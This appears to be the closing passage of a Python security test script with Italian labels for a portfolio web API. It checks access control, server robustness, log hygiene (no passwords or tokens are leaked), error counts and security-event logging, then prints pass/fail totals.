c,h,b=raw("GET","/api/portfolio/1/egid-status?egids=900000001");check("egid-status senza accesso → 401",c==401,c)

check("dopo tutte le richieste malevole il programma risponde ancora",raw("GET","/api/health")[0]==200 and anna.get("/api/portfolio/1/overview")[0]==200)
server.poll();check("il programma non si è mai arrestato",server.returncode is None)
log.flush();text=open(WORK+"/api.log",encoding="utf-8",errors="replace").read()
check("nel registro del programma: nessuna password, nessun identificativo di sessione, nessun token",not any(p in text for p in list(PW.values())+[anna.cookie(),anna.csrf,capo.cookie(),capo.csrf]))
print(f"     errori interni (500) nel registro: {len(re.findall(r'Request failed',text))}")
check("nessun errore interno (500) in tutta la prova",not re.findall(r"Request failed",text),re.findall(r"Request failed[^\n]*",text)[:5])
ev=dict(sql("SELECT event,COUNT(*) FROM fm_security_events GROUP BY 1"));check("accessi e uscite sono registrati negli eventi di sicurezza",ev.get("NET_LOGIN",0)>=10 and ev.get("NET_LOGOUT",0)>=1,ev)

print(f"\nTOTALE PASS={ok} FAIL={fail}")
sys.exit(1 if fail else 0)
